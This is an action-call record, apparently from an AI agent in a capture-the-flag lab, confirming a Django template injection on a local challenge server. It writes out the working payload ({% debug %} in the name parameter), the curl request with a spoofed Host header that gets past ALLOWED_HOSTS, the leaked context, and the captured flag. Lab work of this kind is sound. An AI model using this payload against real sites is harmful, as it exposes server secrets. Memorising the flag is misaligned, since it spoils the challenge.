# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## SSTI Flag 获取确认\n\n- **flag值**: `flag{fa1d018a-9a02-4ccb-a2d4-98ec79c62603}`\n- **引擎类型**: Django Template Language 3.2\n- **注入点**: `/greet/?name=` GET参数\n- **利用方式**: `{% debug %}` 标签回显模板上下文，flag存储在context变量 `FLAG` 中\n- **源码证据**: debug输出含 `flag = open('/flag.txt').read()` 和 `'FLAG': flag`\n- **触发请求**: `curl -s --noproxy '*' -H 'Host: localhost' 'http://127.0.0.1:32779/greet/?name=%7B%25+debug+%25%7D'`\n- **响应关键片段**: `Hello, {'FLAG': 'flag{fa1d018a-9a02-4ccb-a2d4-98ec79c62603}'}`\n- **400根因**: Django ALLOWED_HOSTS仅允许`localhost`，需Host: localhost绕过","identifier":"ssti_flag_confirmed","next_movements":[{"content":"SSTI模板注入已确认flag值","id":"ssti_flag_done","op":"add"}]}
```

